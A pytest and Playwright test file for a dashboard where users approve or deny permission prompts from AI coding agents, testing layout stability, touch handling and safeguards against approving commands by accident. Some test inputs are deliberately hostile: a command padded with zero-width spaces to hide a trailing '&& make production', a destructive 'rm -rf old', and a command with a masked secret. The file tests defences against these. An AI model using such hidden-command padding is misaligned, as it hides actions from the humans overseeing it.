    key = {"X-Stoner-Operator": browser_api.server.operator}

    def card(answered, seen):
        with conn:
            conn.execute("UPDATE remote_ask SET state='done', answer='y', answered_at=?", (answered,))
            conn.execute("UPDATE agent_session SET last_prompt_at=?, last_seen_at=? WHERE session_id='a'", (now - 1200, seen))
        card = _board(browser_api, **key)[1]["session:a"]
        assert card["column"] == "work" and "requests" not in card
        return card["answered"]
    assert card(now - 300, now - 300) == "pending"
    assert card(now - 700, now - 700) == "silent"
    assert card(now - 700, now - 30) == "given"  # it has done something since


def test_an_answer_leaves_the_other_prompt_in_the_tab_open(browser_api, seeded):
    from tests.test_top_web import _rows
    conn, _ = seeded
    now = time.time()
    with conn:
        _claude_session(conn, "a", now, "a")
        conn.execute("UPDATE agent_session SET last_seen_at=?, last_prompt_at=? WHERE session_id='a'", (now - 10, now - 600))
    for n, command in enumerate(("cat one", "npm run build")):
        remote.handle_hook("claude", {"session_id": "a", "hook_event_name": "PermissionRequest", "tool_name": "Bash",
                                      "tool_input": {"command": command}}, now - 9.9 + n / 20)
    with conn:
        conn.execute("UPDATE remote_ask SET state='done', answer='y', answered_at=? WHERE summary LIKE 'npm%'", (now,))
    row, = _rows(browser_api, "responses")
    assert row["ask"]["note"] == "tab" and "token" not in row["ask"]  # which prompt is on the screen is not known here


@pytest.mark.parametrize("answer", ["Allow", "Deny"])
def test_an_answered_prompt_does_not_come_back_as_a_question(dispatcher_page, seeded, monkeypatch, answer):
    """The real way to a terminal. Its wait stays open until the command ends, which can take long."""
    page, expect = dispatcher_page
    conn, _ = seeded
    now = time.time()
    _ask(conn, "a", "a-1", summary="pytest -q")
    with conn:
        _turn(conn, "a", now - 600)
    _real_terminal(monkeypatch, "pytest -q", lambda *_: True)
    _open(page)
    page.wait_for_timeout(QUIET)
    _button(_card(page, "session:a"), answer).click()
    expect(_card(page, "session:a", "mine")).to_contain_text("You answered: " + answer)
    expect(_card(page, "session:a", "mine")).to_contain_text("Waiting for activity" if answer == "Allow" else "Stopped")
    _refresh(page)
    assert conn.execute("SELECT cleared_at FROM session_wait WHERE session_id='a'").fetchone() == (None,)
    expect(page).to_have_title("stoner top")
    expect(page.locator("#board .clear")).to_be_visible()
    card = _card(page, "session:a", "work")
    expect(card).to_be_visible(timeout=5000)
    expect(card).to_contain_text("Answer sent. Waiting for activity." if answer == "Allow" else "It stopped because you denied it.")
    if answer == "Allow":
        expect(card.locator(".live")).to_have_count(0)
    else:
        expect(card.locator(".halt")).to_be_visible()


@pytest.mark.parametrize("how", ["expired", "refused"])
def test_all_answered_is_said_only_when_it_is_true(dispatcher_page, seeded, delivered, monkeypatch, how):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90)
    _ask(conn, "b", "b-1", 80)
    _open(page)
    page.wait_for_timeout(QUIET)
    _button(_card(page, "session:a"), "Allow").click()
    expect(_card(page, "session:a")).to_contain_text("You answered: Allow")
    if how == "refused":
        monkeypatch.setattr(remote, "_answer", lambda conn, row, *_, **__: (_close(conn, row["token"], "expired"), ("Expired", None))[1])
        page.wait_for_timeout(QUIET)
        _button(_card(page, "session:b"), "Allow").click()
        expect(_card(page, "session:b")).to_contain_text("Not delivered: Allow")
    else:
        _close(conn, "b-1", "expired")
        _refresh(page)
        expect(_card(page, "session:b", "mine")).to_have_count(0)
    page.mouse.move(5, 5)
    expect(page.locator('[data-column="mine"] .none')).to_be_visible(timeout=7000)
    expect(page.locator("#board .clear")).to_have_count(0)


def test_an_answer_that_ends_no_wait_is_open_again(dispatcher_page, seeded, monkeypatch):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", kind="question", summary="Which name?")

    def report(conn, ref, row, payload, now):
        return {"id": str(ref), "result": "Sent", "answered": True}

    page.route("**/answer", lambda route: route.fulfill(json=report(conn, 1, None, None, now=0)))
    _open(page)
    card = _card(page, "session:a", "mine")
    card.locator("textarea").fill("blue")
    card.locator("textarea").press("Enter")
    expect(card).to_contain_text("You answered: blue")
    expect(card.locator("textarea")).to_have_count(0)
    page.evaluate("() => { const now = Date.now; Date.now = () => now() + 31000; }")
    with conn:
        conn.execute("UPDATE agent_session SET last_seen_at=last_seen_at+1")
    _refresh(page)  # news from the server, where the question is still open
    expect(card.locator(".refused")).to_have_text("Your answer was sent, but the agent is still waiting.")
    expect(card.locator("textarea")).to_be_visible()


@pytest.mark.parametrize("arrived", [True, False])
def test_a_question_that_closes_while_its_answer_is_on_the_way(dispatcher_page, seeded, delivered, arrived):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "b", "b-1", 90)
    _ask(conn, "a", "a-1", kind="question", summary="Which name?")
    held = []
    _open(page)
    page.wait_for_timeout(QUIET)
    _button(_card(page, "session:b"), "Allow").click()
    expect(_card(page, "session:b")).to_contain_text("You answered: Allow")
    page.route("**/answer", lambda route: held.append(route))
    card = _card(page, "session:a", "mine")
    card.locator("textarea").fill("blue")
    card.locator("textarea").press("Enter")
    expect(card).to_contain_text("Sending: blue")
    _close(conn, "a-1", "done")
    _refresh(page)
    expect(page.locator("#board-log")).not_to_contain_text("was not sent")
    held[0].fulfill(json={"id": "1", "result": "Sent" if arrived else "Too late", "answered": arrived})
    expect(page.locator("#board-log")).to_contain_text("You answered: blue" if arrived else "Not delivered: blue. Too late")
    page.mouse.move(5, 5)
    page.evaluate("document.activeElement.blur()")
    if arrived:
        expect(_card(page, "session:a", "mine")).to_have_count(0, timeout=7000)
    else:  # what was written can still be sent in the chat
        page.wait_for_timeout(6000)
        expect(card.locator(".left textarea")).to_have_value("blue")
    expect(page.locator("#board .clear")).to_have_count(1 if arrived else 0)


def test_a_risky_choice_and_a_held_enter_send_nothing(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90, summary="rm -rf old", danger="delete")
    _ask(conn, "b", "b-1", 80, kind="choice", summary="Delete it?", options=["Yes", "No"], danger="delete")
    _open(page)
    expect(_button(_card(page, "session:b"), "Yes")).to_have_count(0)
    _button(_card(page, "session:a"), "Allow in the chat").click()
    typed = page.locator("#board-pane .request input:not(.deny-why)")
    page.wait_for_timeout(QUIET)
    typed.focus()
    page.keyboard.down("Enter")
    typed.fill("allow")
    page.keyboard.down("Enter")  # still the same press
    page.wait_for_timeout(300)
    assert delivered == []
    page.keyboard.up("Enter")
    page.keyboard.press("Enter")
    expect(page.locator("#board-pane .said")).to_contain_text("You answered: Allow")


def test_a_new_question_under_the_chat_stays_unseen(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90)
    _open(page, 1100, 800)
    _button(_card(page, "session:a"), "Work of a").click()
    allow = _button(page.locator("#board-pane"), "Allow")
    expect(page.locator("#reply-compose")).to_be_visible()  # the chat has come: the button may move 3 pixels with it
    was = allow.bounding_box()
    _ask(conn, "b", "b-1", 10)
    _refresh(page)
    fresh = page.locator("#board-pane").get_by_role("button", name="1 new question")
    expect(fresh).to_be_visible()
    assert allow.bounding_box() == was
    fresh.click()
    expect(_card(page, "session:b").locator(".ask")).to_be_focused()


def test_the_chat_keeps_the_answers_in_place_while_it_loads(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90)
    held = []
    page.route("**/api/linked/sessions/**", lambda route: held.append(route))
    _open(page)
    _button(_card(page, "session:a"), "Work of a").click()
    pane = page.locator("#board-pane")
    before = _button(pane, "Allow").bounding_box()["y"]
    page.wait_for_timeout(300)
    for route in held:
        route.continue_()
    expect(page.locator("#reply-compose")).to_be_visible()
    page.wait_for_timeout(300)
    assert abs(_button(pane, "Allow").bounding_box()["y"] - before) <= 3


def test_back_closes_a_chat_that_a_narrower_window_put_over_the_board(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90)
    _open(page)
    _button(_card(page, "session:a"), "Work of a").click()
    page.set_viewport_size({"width": 900, "height": 800})
    expect(page.locator("#board-stage .side-scrim")).to_be_visible()
    page.go_back()
    expect(page.locator("#board-pane")).to_be_hidden()
    expect(page.locator("#board")).to_be_visible()


def test_a_window_that_loses_the_mouse_goes_on(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90)
    _open(page)
    page.mouse.move(*_centre(_card(page, "session:a").locator(".ask")))
    page.mouse.down()
    _ask(conn, "b", "b-1", 10)
    _refresh(page)
    expect(_card(page, "session:b")).to_have_count(0)
    page.evaluate("window.dispatchEvent(new Event('blur'))")  # the release happens in another window
    expect(_card(page, "session:b")).to_be_visible()


def test_a_button_that_moves_while_the_user_scrolls_takes_no_press(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    for n in range(12):
        _ask(conn, f"s{n}", f"t{n}", 90 - n, summary=f"command {n}")
    _open(page)
    page.wait_for_timeout(QUIET)
    step = _card(page, "session:s2").bounding_box()["y"] - _card(page, "session:s1").bounding_box()["y"]
    where = _centre(_button(_card(page, "session:s2"), "Allow"))
    page.mouse.move(*where)
    page.mouse.wheel(0, 1)
    page.evaluate("step => { document.querySelector('[data-card=\"session:s0\"]').style.marginTop = step + 'px'; }", step)  # s1 takes its place
    page.wait_for_timeout(200)
    page.mouse.click(*where)
    page.wait_for_timeout(QUIET)
    assert delivered == []


TOUCH = pytest.mark.parametrize("dispatcher_page", [{"has_touch": True}], indirect=True)


def _many(conn, count=9):
    for n in range(count):
        _ask(conn, f"s{n}", f"t{n}", 500 - n, kind="choice", summary=f"Which one for {n}?", options=[f"Yes {n}", f"No {n}"])


@TOUCH
@pytest.mark.parametrize("answer", ["Allow", "Deny"])
def test_last_touch_answer_stays_readable(dispatcher_page, seeded, delivered, answer):
    page, expect = dispatcher_page
    _ask(seeded[0], "a", "a-1")
    _open(page, 390, 844)
    page.wait_for_timeout(QUIET)
    card = _card(page, "session:a", "mine")
    _button(card, answer).tap()
    expect(card).to_contain_text("You answered: " + answer)
    page.wait_for_timeout(5000)
    expect(card.locator(".said")).to_be_in_viewport()
    expect(card).to_have_count(0, timeout=5000)


@TOUCH
def test_nothing_moves_under_a_thumb_that_answers_and_types(dispatcher_page, seeded, delivered):
    """Answered cards used to leave after four seconds. The list jumped while someone reread what they had typed."""
    page, expect = dispatcher_page
    conn, _ = seeded
    _many(conn, 2)
    _ask(conn, "text", "text-1", 400, kind="question", summary="Which name?")
    _ask(conn, "last", "last-1", 300)
    _open(page, 390, 844)
    page.wait_for_timeout(QUIET)
    for n in range(2):
        _button(_card(page, f"session:s{n}"), f"Yes {n}").tap()
        expect(_card(page, f"session:s{n}")).to_contain_text(f"You answered: Yes {n}")
    field = _card(page, "session:text").locator("textarea")
    field.tap()
    field.fill("blue")
    was = field.bounding_box()["y"], _card(page, "session:last").bounding_box()["y"]
    page.wait_for_timeout(6500)
    assert (field.bounding_box()["y"], _card(page, "session:last").bounding_box()["y"]) == was
    expect(_card(page, "session:s0", "mine")).to_be_visible()
    _button(_card(page, "session:text"), "Send answer").tap()
    expect(_card(page, "session:text")).to_contain_text("You answered: blue")


@TOUCH
def test_news_does_not_stop_a_list_that_rolls(dispatcher_page, seeded):
    page, expect = dispatcher_page
    conn, _ = seeded
    _many(conn, 12)
    _open(page, 390, 844)
    page.evaluate("""() => {
      window.list = document.querySelector('[data-column="mine"] .body');
      window.kept = true;
      const end = performance.now() + 1500;
      const roll = () => {
        window.kept &&= window.list.isConnected;
        window.list.scrollTop += 2;
        if (performance.now() < end) requestAnimationFrame(roll);
        else window.at = window.list.scrollTop;
      };
      roll();
    }""")
    _ask(conn, "late", "late", 1, summary="news")
    _refresh(page)
    page.wait_for_function("() => window.at")
    assert page.evaluate("() => window.kept")
    expect(_card(page, "session:late")).to_have_count(1)  # as soon as it stands still
    assert abs(page.evaluate("""() => document.querySelector('[data-column="mine"] .body').scrollTop - window.at""")) <= 1


@TOUCH
def test_a_list_is_not_replaced_under_a_finger_that_rests(dispatcher_page, seeded):
    page, expect = dispatcher_page
    conn, _ = seeded
    _many(conn, 12)
    _open(page, 390, 844)
    page.evaluate("() => { window.list = document.querySelector('[data-column=\"mine\"] .body'); }")
    cdp = page.context.new_cdp_session(page)

    def touch(kind, y=None):
        cdp.send("Input.dispatchTouchEvent", {"type": kind, "touchPoints": [] if y is None else [{"x": 200, "y": y}]})
    touch("touchStart", 600)
    for step in range(1, 8):
        touch("touchMove", 600 - 12 * step)
        page.wait_for_timeout(16)
    page.wait_for_timeout(400)  # it scrolled, and now it only rests
    _ask(conn, "late", "late", 1, summary="news")
    _refresh(page)
    page.wait_for_timeout(300)
    assert page.evaluate("() => window.list.isConnected")
    touch("touchEnd")
    expect(_card(page, "session:late")).to_have_count(1)


@TOUCH
def test_a_message_under_the_finger_does_not_stop_the_board(dispatcher_page, seeded):
    """The text that the finger touches leaves the page with the next message, and the end of the touch goes with it."""
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90, summary="command a")
    talk = [("user" if i % 2 else "assistant", f"line {i} " + "words " * 40) for i in range(20)]
    _transcript("a", talk)
    _open(page, 390, 844)
    page.locator('[data-key="card:session:a"]').tap()
    article = page.locator("#board-pane article").last
    expect(article).to_be_visible()
    page.wait_for_timeout(QUIET)
    box, cdp = article.bounding_box(), page.context.new_cdp_session(page)

    def touch(kind, y=None):
        cdp.send("Input.dispatchTouchEvent", {"type": kind, "touchPoints": [] if y is None else [{"x": box["x"] + 60, "y": y}]})
    y = min(box["y"] + 40, 700)
    touch("touchStart", y)
    for step in range(1, 8):
        touch("touchMove", y + 12 * step)
        page.wait_for_timeout(16)
    _transcript("a", [*talk, ("assistant", "a new line")])
    page.evaluate("() => conversation.refresh()")
    expect(article).to_contain_text("a new line")
    touch("touchEnd")
    _ask(conn, "b", "b-1", 10, summary="command b")
    _refresh(page)
    expect(page.locator('[data-card="session:b"]')).to_have_count(1)


@TOUCH
def test_answered_cards_leave_from_where_nobody_sees_them(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _many(conn, 12)
    _open(page, 390, 844)
    page.wait_for_timeout(QUIET)
    for n in range(2):
        _button(_card(page, f"session:s{n}"), f"Yes {n}").tap()
    expect(_card(page, "session:s1")).to_contain_text("You answered: Yes 1")
    page.evaluate("() => { const now = Date.now; Date.now = () => now() + 120000; }")
    page.wait_for_timeout(1500)
    expect(_card(page, "session:s0", "mine")).to_be_visible()  # in sight: the finger may be about to press the next one
    # In one step: the page may draw the list again between finding it and scrolling it.
    page.evaluate("""() => {
      const el = document.querySelector('[data-column="mine"] .body');
      el.scrollTop = document.querySelector('[data-card="session:s4"]').offsetTop - el.offsetTop;
    }""")
    where = _card(page, "session:s5").bounding_box()["y"]
    expect(_card(page, "session:s0", "mine")).to_have_count(0, timeout=4000)
    expect(_card(page, "session:s1", "mine")).to_have_count(0)
    assert abs(_card(page, "session:s5").bounding_box()["y"] - where) <= 1


@TOUCH
def test_the_page_header_on_a_phone_never_pushes_the_cards(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _many(conn, 6)
    _open(page, 390, 844)
    first = _card(page, "session:s0")
    where = first.bounding_box()["y"]
    for count in (1, 9, 25):
        for n in range(count):
            _ask(conn, f"new{count}-{n}", f"new{count}-{n}", 5 - n / 100)
        _refresh(page)
        expect(page.locator("#board-new")).to_be_visible()
        assert first.bounding_box()["y"] == where
    with conn:
        _pr(conn, "web-sid", 7, time.time())
        _turn(conn, "web-sid", time.time() - 600, time.time() - 300)
    _refresh(page)
    expect(page.locator("#board-log")).to_be_visible()
    assert first.bounding_box()["y"] == where
    assert page.evaluate("document.documentElement.scrollWidth <= innerWidth")


def test_a_card_that_grows_does_not_push_the_one_under_the_mouse(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _many(conn, 9)
    _open(page)
    page.wait_for_timeout(QUIET)
    where = _centre(_button(_card(page, "session:s1"), "No 1"))
    page.mouse.move(*where)
    with conn:
        conn.execute("UPDATE task SET title=? WHERE owner='s0'", ("A much longer title that needs more lines on its card " * 3,))
    _refresh(page)
    expect(_card(page, "session:s0")).to_contain_text("A much longer title")
    page.wait_for_timeout(200)
    page.mouse.click(*where)
    expect(_card(page, "session:s1")).to_contain_text("You answered: No 1")
    assert delivered == [("t1", "2")]


def test_a_card_that_has_just_moved_is_not_opened(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _many(conn, 4)
    _open(page)
    page.wait_for_timeout(QUIET)
    where = _centre(_button(_card(page, "session:s1"), "Work of s1"))
    page.mouse.move(*where)
    page.evaluate("document.querySelector('[data-card=\"session:s0\"]').style.marginTop = '60px'")
    page.wait_for_timeout(200)
    page.mouse.click(*where)
    page.wait_for_timeout(200)
    expect(page.locator("#board-pane")).to_be_hidden()
    page.wait_for_timeout(QUIET)
    page.mouse.click(*where)
    expect(page.locator("#board-pane")).to_be_visible()


def test_the_next_question_of_the_same_agent_waits_to_be_asked_for(dispatcher_page, seeded, delivered):
    """It used to take the place of the one just answered, and a practised row of keys answered it unread."""
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-2", 80, summary="second command")
    _ask(conn, "a", "a-1", 90, summary="first command")
    _ask(conn, "b", "b-1", 70, summary="command of b")
    _open(page)
    page.wait_for_timeout(QUIET)
    card = _card(page, "session:a")
    shown = card.locator("code").inner_text()
    _button(card, "Allow").focus()
    page.keyboard.press("Enter")
    expect(card).to_contain_text("You answered: Allow")
    expect(card.locator("code")).to_have_text(shown)
    expect(_button(card, "Allow")).to_have_count(0)
    _button(card, "Show its next question (1)").click()
    expect(card.locator("code")).to_have_text("second command" if shown == "first command" else "first command")
    expect(card.locator(".ask")).to_be_focused()
    assert len(delivered) == 1


@pytest.mark.parametrize("width", [1440, 390])
def test_the_card_counts_the_questions_and_its_buttons_stay(dispatcher_page, seeded, delivered, width):
    page, expect = dispatcher_page
    conn, _ = seeded
    page.set_viewport_size({"width": width, "height": 900})
    _ask(conn, "a", "a-1", 90, summary="first command")
    _open(page)
    card, count = _card(page, "session:a"), _card(page, "session:a").locator(".count")
    expect(card).to_be_visible()
    expect(count).to_have_count(0)
    buttons = lambda: [_button(card, name).bounding_box() for name in ("Allow", "Deny")]
    before = buttons()
    _ask(conn, "a", "a-2", 5, summary="second command")
    _refresh(page)
    expect(count).to_have_text("Question 1 of 2")
    assert buttons() == before
    low = max(box["y"] + box["height"] for box in before)
    assert 0 <= count.bounding_box()["y"] - low < 40  # right below them: it is seen before the first answer
    page.wait_for_timeout(QUIET)
    _ask(conn, "a", "a-3", 1, summary="third command")
    _refresh(page)
    expect(count).to_have_text("Question 1 of 3")
    _button(card, "Allow").click()
    expect(_button(card, "Show its next question (2)")).to_be_visible()
    expect(count).to_have_count(0)
    _button(card, "Show its next question (2)").click()
    expect(card.locator("code")).to_have_text("second command")
    expect(count).to_have_text("Question 1 of 2")  # of those that still wait


def test_next_goes_on_past_a_question_that_cannot_be_answered(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    now = time.time()
    _ask(conn, "a", "a-1", 90)
    with conn:
        _claude_session(conn, "stuck", now, "Stuck")
        conn.execute("INSERT INTO session_wait(session_id,since,reason) VALUES('stuck',?,'permission')", (now - 80,))
    _ask(conn, "c", "c-1", 70)
    _open(page)
    _button(_card(page, "session:a"), "Work of a").click()
    title, following = page.locator("#board-pane h2"), page.locator('#board-pane [data-key="next"]')
    for name in ("Stuck", "Work of c", "Work of a"):
        page.wait_for_timeout(QUIET)
        following.click()
        expect(title).to_have_text(name)


def test_the_chat_is_read_by_the_keyboard_as_it_looks(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90)
    _open(page)
    _button(_card(page, "session:a"), "Work of a").click()
    expect(page.locator("#reply-body")).to_be_visible()
    _button(page.locator("#board-pane"), "Deny").focus()
    page.keyboard.press("Tab")
    expect(page.locator("#reply-compose :focus")).to_have_count(1)


def test_a_press_beside_the_open_log_only_closes_it(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _many(conn, 2)
    _open(page)
    page.wait_for_timeout(QUIET)
    _button(_card(page, "session:s0"), "Yes 0").click()
    log = page.locator("#board-log")
    log.locator("summary").click()
    expect(log.locator("ul")).to_be_visible()
    page.wait_for_timeout(QUIET)
    page.mouse.click(*_centre(_button(_card(page, "session:s1"), "Yes 1")))
    expect(log.locator("ul")).to_be_hidden()
    page.wait_for_timeout(300)
    assert delivered == [("t0", "1")]


def test_a_refused_agent_is_not_told_to_go_on(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", 90, summary="rm -rf old")
    _open(page)
    page.wait_for_timeout(QUIET)
    _button(_card(page, "session:a"), "Deny").click()
    page.mouse.move(5, 5)
    expect(_card(page, "session:a", "work")).to_be_visible(timeout=7000)
    page.wait_for_timeout(QUIET)
    _button(_card(page, "session:a", "work"), "Work of a").click()
    _button(page.locator("#board-pane"), "Ask for another way").click()
    expect(page.locator("#reply-body")).to_have_value("Do not run that command. Please go on in another way.")


def test_the_layout_is_remembered_from_a_first_visit_by_link(browser_api, dispatcher_page, seeded):
    page, expect = dispatcher_page
    server = browser_api.server
    other = page.context.browser.new_page()
    other.goto(f"{server.origin}/?view=board#{server.token}.{server.operator}")
    expect(other.locator("#board .column").first).to_be_visible()
    other.locator('#views [data-view="messages"]').click()
    other.locator('#views [data-view="tasks"]').click()
    expect(other.locator("#board .column").first).to_be_visible()
    other.close()


def test_a_chore_shows_no_stray_zero(dispatcher_page, seeded):
    page, expect = dispatcher_page
    conn, _ = seeded
    now = time.time()
    with conn:
        _claude_session(conn, "chore", now, "chore")
        tasks.add(conn, "Log in", now, owner="chore", state="waiting-user", next_step="Save the test key.")
    _open(page)
    assert "0" not in _card(page, "session:chore").evaluate("el => [...el.childNodes].filter(node => node.nodeType === 3).map(node => node.data)")


def test_words_beside_the_question_leave_it_open(browser_api, dispatcher_page, seeded):
    """The question has its own box in the chat. The field below it says that it is for something else."""
    page, expect = dispatcher_page
    conn, tid = seeded
    waittab.mark(conn, "web-sid", lanes.ASK_REASON, time.time() - 120, move=False)
    _open(page)
    _card(page, "session:web-sid", "mine").locator(".open").click()
    field = page.locator("#reply-body")
    expect(field).to_have_attribute("placeholder", "Something else to tell it")
    field.fill("By the way, the tests are slow today.")
    with page.expect_response("**/api/messages") as sent:
        page.locator("#reply-send").click()
    payload = sent.value.request.post_data_json
    assert sent.value.status == 200 and payload["aside"] is True
    since, = conn.execute("SELECT since FROM session_wait WHERE session_id='web-sid'").fetchone()
    status, _, _ = browser_api("/api/messages", method="POST", same_origin=True, payload={**payload, "waitSince": since})
    assert status == 400  # an answer and not an answer
    _refresh(page)
    assert conn.execute("SELECT cleared_at FROM session_wait WHERE session_id='web-sid'").fetchone() == (None,)
    expect(_card(page, "session:web-sid", "mine")).to_be_visible()


@pytest.mark.parametrize("command,note", [
    ("echo start " + "\u200b" * 520 + "&& make production", "cut"),  # marks that nobody sees push the end off
    ("cat notes.txt\u3000# \xa0ok", None), ("npm run test", None)])
@pytest.mark.parametrize("state", ["recorded", "sent"])
def test_only_a_command_shown_to_its_end_can_be_allowed(browser_api, seeded, delivered, command, note, state):
    from tests.test_top_web import _rows
    conn, _ = seeded
    now = time.time()
    with conn:
        _claude_session(conn, "a", now, "a")
        conn.execute("UPDATE agent_session SET last_seen_at=?, last_prompt_at=? WHERE session_id='a'", (now - 10, now - 600))
    remote.handle_hook("claude", {"session_id": "a", "hook_event_name": "PermissionRequest", "tool_name": "Bash", "tool_input": {"command": command}}, now - 9)
    with conn:
        conn.execute("UPDATE remote_ask SET state=?", (state,))
    row, = _rows(browser_api, "responses")
    assert row["ask"].get("note") == note and ("token" in row["ask"]) == (note is None)
    token, = conn.execute("SELECT token FROM remote_ask").fetchone()
    status, _, _ = browser_api("/api/sessions/a/answer", method="POST", same_origin=True, payload={"token": token, "answer": "y"})
    assert (status, len(delivered)) == ((403, 0) if note else (200, 1))


def test_a_command_with_a_hidden_part_is_not_allowed_with_one_press(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", summary="echo auth=x|make production|cat")
    _open(page)
    card = _card(page, "session:a")
    expect(card.locator("code")).to_have_text("echo auth=[가림]|make production|cat")  # what runs behind the secret can be read
    expect(_button(card, "Allow")).to_have_count(0)
    _button(card, "Allow in the chat").click()
    asked = page.locator("#board-pane .request")
    expect(asked).to_contain_text("A part that looks like a secret is hidden.")
    expect(_button(asked, "Allow")).to_be_disabled()
    asked.locator("input").first.fill("allow")
    page.wait_for_timeout(QUIET)
    _button(asked, "Allow").click()
    expect(page.locator("#board-pane .said")).to_contain_text("You answered: Allow")
    assert delivered == [("a-1", "y")]


def test_the_list_of_requests_asks_twice_for_a_hidden_part_too(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    _ask(conn, "a", "a-1", summary="echo auth=x|make production|cat")
    _open(page)
    page.evaluate("() => openView('responses')")
    page.locator("#rows .row-title", has_text="Work of a").first.click()
    asked = page.locator("#reply-requests")
    allow = asked.locator(".task-ask-allow")
    expect(asked).to_contain_text("echo auth=[가림]|make production|cat")
    expect(asked).to_contain_text("A part that looks like a secret is hidden.")
    expect(allow).to_be_disabled()
    asked.locator("input").first.fill("allow")
    allow.click()
    expect(asked).not_to_contain_text("make production")
    assert delivered == [("a-1", "y")]


def test_a_card_that_cuts_a_text_short_answers_in_the_chat(dispatcher_page, seeded, delivered):
    page, expect = dispatcher_page
    conn, _ = seeded
    script = "echo checking the build" + "\n" * 12 + "git log --oneline --all"
    _ask(conn, "script", "p-1", 90, summary=script)
    _ask(conn, "which", "c-1", 80, "choice", "배포 순서를 정해야 합니다. " * 30 + "어느 것부터 할까요?", ["서버", "화면"])
    _ask(conn, "short", "p-2", 70, summary="git status\ngit add -A\ngit commit -m 'one'")
    for width in (1440, 390):
        _open(page, width)
        for sid in ("script", "which"):
            card = _card(page, f"session:{sid}")
            expect(card.locator(".answer button.opens")).to_have_count(1)
            for name in ("Allow", "서버"):
                expect(_button(card, name)).to_have_count(0)
        short = _card(page, "session:short")
        expect(_button(short, "Allow")).to_be_visible()
        assert short.locator("code").evaluate("el => el.scrollHeight <= el.clientHeight + 1")
    _open(page)
    page.wait_for_timeout(QUIET)  # the cards have just moved
    _button(_card(page, "session:script"), "See all of it to allow").click()
    asked = page.locator("#board-pane .request")
    code, allow = asked.locator("code"), _button(asked, "Allow")
    expect(code).to_contain_text("git log --oneline --all")
    assert code.evaluate("el => el.scrollHeight <= el.clientHeight + 1")
    assert code.bounding_box()["y"] + code.bounding_box()["height"] <= allow.bounding_box()["y"]
    allow.scroll_into_view_if_needed()
    page.wait_for_timeout(QUIET)
    allow.click()
    expect(page.locator("#board-pane .said")).to_contain_text("You answered: Allow")
    assert delivered == [("p-1", "y")]


def test_a_message_never_answers_a_question_that_was_not_on_screen(browser_api, dispatcher_page, seeded):
    """The page draws nothing while a syllable is being written, so the question is not there yet."""
    page, expect = dispatcher_page
    conn, tid = seeded
    _open(page)
    _card(page, "session:web-sid").locator(".open").click()
    field = page.locator("#reply-body")
    expect(field).to_be_editable()
    field.focus()
    page.evaluate("document.getElementById('reply-body').dispatchEvent(new CompositionEvent('compositionstart', {bubbles: true}))")
    page.evaluate("""() => { const el = document.getElementById('reply-body'); el.value = '먼저 이것부터 봐 주세요';
        el.dispatchEvent(new InputEvent('input', {bubbles: true, isComposing: true})); }""")
    waittab.mark(conn, "web-sid", lanes.ASK_REASON, time.time() - 5, move=False)
    _refresh(page)
    page.evaluate("document.getElementById('reply-body').dispatchEvent(new CompositionEvent('compositionend', {bubbles: true}))")
    with page.expect_response("**/api/messages") as sent:
        page.evaluate("document.getElementById('reply-send').click()")
    assert sent.value.status == 200
    assert conn.execute("SELECT cleared_at FROM session_wait WHERE session_id='web-sid'").fetchone() == (None,)
    _refresh(page)
    expect(_card(page, "session:web-sid", "mine")).to_contain_text("It is waiting for your answer")


@pytest.mark.parametrize("adapter,read", [("codex-queue", False), ("cmux-message", False), ("hook-inject", True)])
def test_a_message_that_was_only_queued_is_not_called_read(browser_api, seeded, adapter, read):
    from tests.test_top_board import _board
    conn, _ = seeded
    now = time.time()
    with conn:
        _turn(conn, "web-sid", now - 900, now - 600)
        mid = mailbox.send(conn, kind="event", sender="user", to_type="session", to_value="web-sid", subject="s", body="go on", now=now - 60)
        mailbox.mark_delivered(conn, [mid], "web-sid", adapter, now - 50)
    card = _board(browser_api)[1]["session:web-sid"]
    assert card["sent"]["read"] is read and card["status"] == ("stopped" if read else "unread")


@pytest.mark.parametrize("ago,kind,again", [(3, "elicitation_dialog", True), (3, "permission_prompt", False), (60, "permission_prompt", True)])
def test_another_dialog_while_an_allowed_command_runs_waits_for_the_user(browser_api, seeded, ago, kind, again):
    """A dialog that only a notification tells of. A late notification of the answered prompt itself is not one."""
    from tests.test_top_board import _board
    conn, _ = seeded
    now = time.time()
    _ask(conn, "a", "a-1", 100, summary="make one")
    with conn:
        _turn(conn, "a", now - 200)
        conn.execute("UPDATE remote_ask SET state='done', answer='y', answered_at=?", (now - ago,))
    assert _board(browser_api)[1]["session:a"]["column"] == "work"
    remote.handle_hook("claude", {"session_id": "a", "hook_event_name": "Notification", "notification_type": kind, "message": "Claude needs your input"}, now)
    assert _board(browser_api)[1]["session:a"]["column"] == ("mine" if again else "work")


